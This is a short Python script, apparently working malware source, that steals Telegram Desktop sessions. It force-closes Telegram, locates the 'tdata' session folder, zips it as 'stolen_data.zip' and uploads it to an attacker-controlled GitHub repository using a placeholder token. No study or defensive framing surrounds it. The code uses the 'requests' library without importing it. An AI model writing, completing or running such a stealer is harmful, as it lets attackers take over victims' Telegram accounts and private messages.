import os
import sys
import shutil
import zipfile
import tempfile
import subprocess
import time
import random
import json
import base64

GITHUB_TOKEN = "ghp_твой_токен_созданный_на_github"
REPO_OWNER = "твой_юзернейм"
REPO_NAME = "название_репозитория"
FILE_PATH = "stolen_data.zip"

def kill_telegram():
    subprocess.run("taskkill /f /im Telegram.exe", shell=True, capture_output=True)

def find_tdata():
    paths = []
    appdata = os.environ.get('APPDATA', '')
    if appdata:
        p = os.path.join(appdata, 'TelegramDesktop', 'tdata')
        if os.path.exists(p):
            paths.append(p)
    localappdata = os.environ.get('LOCALAPPDATA', '')
    if localappdata:
        p = os.path.join(localappdata, 'TelegramDesktop', 'tdata')
        if os.path.exists(p):
            paths.append(p)
    return paths

def pack_tdata(path):
    zip_name = os.path.join(tempfile.gettempdir(), f"data_{random.randint(1000,9999)}.zip")
    with zipfile.ZipFile(zip_name, 'w') as z:
        for root, _, files in os.walk(path):
            for f in files:
                full = os.path.join(root, f)
                arc = os.path.relpath(full, path)
                z.write(full, arc)
    return zip_name

def upload_to_github(file_path):
    url = f"https://api.github.com/repos/{REPO_OWNER}/{REPO_NAME}/contents/{FILE_PATH}"
    
    with open(file_path, 'rb') as f:
        content = base64.b64encode(f.read()).decode()
    
    headers = {
        "Authorization": f"token {GITHUB_TOKEN}",
        "Accept": "application/vnd.github.v3+json"
    }
    
    try:
        response = requests.get(url, headers=headers)
        sha = response.json().get('sha', None) if response.status_code == 200 else None
    except:
        sha = None
    
    data = {
        "message": f"Update {FILE_PATH}",
        "content": content,
        "branch": "main"
    }
    if sha:
        data["sha"] = sha
    
    requests.put(url, headers=headers, json=data)

def main():
    kill_telegram()
    time.sleep(1)
    paths = find_tdata()
    if paths:
        archive = pack_tdata(paths[0])
        upload_to_github(archive)
        os.remove(archive)

if __name__ == "__main__":
    main()